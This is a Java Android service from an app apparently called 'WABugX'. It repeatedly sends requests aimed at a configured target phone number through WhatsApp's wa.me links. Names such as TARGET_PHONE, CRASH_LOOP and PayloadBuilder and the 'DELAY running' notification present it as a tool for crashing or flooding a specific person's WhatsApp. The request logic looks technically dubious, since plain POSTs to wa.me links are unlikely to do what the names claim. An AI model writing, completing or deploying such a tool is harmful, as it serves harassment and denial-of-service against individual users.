package com.wabugx.full;

import android.app.*;
import android.content.Intent;
import android.os.*;
import okhttp3.*;

public class DelayService extends Service {
    private static final String CH = "wabugx";
    private OkHttpClient client = new OkHttpClient();

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        startForeground(1, buildNotif());
        new Thread(() -> {
            String phone = PayloadBuilder.encodePhone(Config.TARGET_PHONE);
            for (int i = 0; i < Config.CRASH_LOOP; i++) {
                try {
                    String body = "{\"to\":\"" + phone
                                + "\",\"delay_ms\":" + Config.DELAY_MS
                                + ",\"seq\":" + i + "}";
                    Request req = new Request.Builder()
                        .url("https://wa.me/" + Config.TARGET_PHONE)
                        .post(RequestBody.create(body, MediaType.parse("application/json")))
                        .build();
                    client.newCall(req).execute().close();
                    Thread.sleep(Config.DELAY_MS);
                } catch (Exception e) { }
            }
            stopSelf();
        }).start();
        return START_NOT_STICKY;
    }

    private Notification buildNotif() {
        if (Build.VERSION.SDK_INT >= 26) {
            NotificationManager nm = getSystemService(NotificationManager.class);
            nm.createNotificationChannel(new NotificationChannel(
                CH, "WABugX", NotificationManager.IMPORTANCE_LOW));
        }
        return new Notification.Builder(this, CH)
            .setContentTitle("WABugX").setContentText("DELAY running")
            .setSmallIcon(android.R.drawable.ic_dialog_alert).build();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
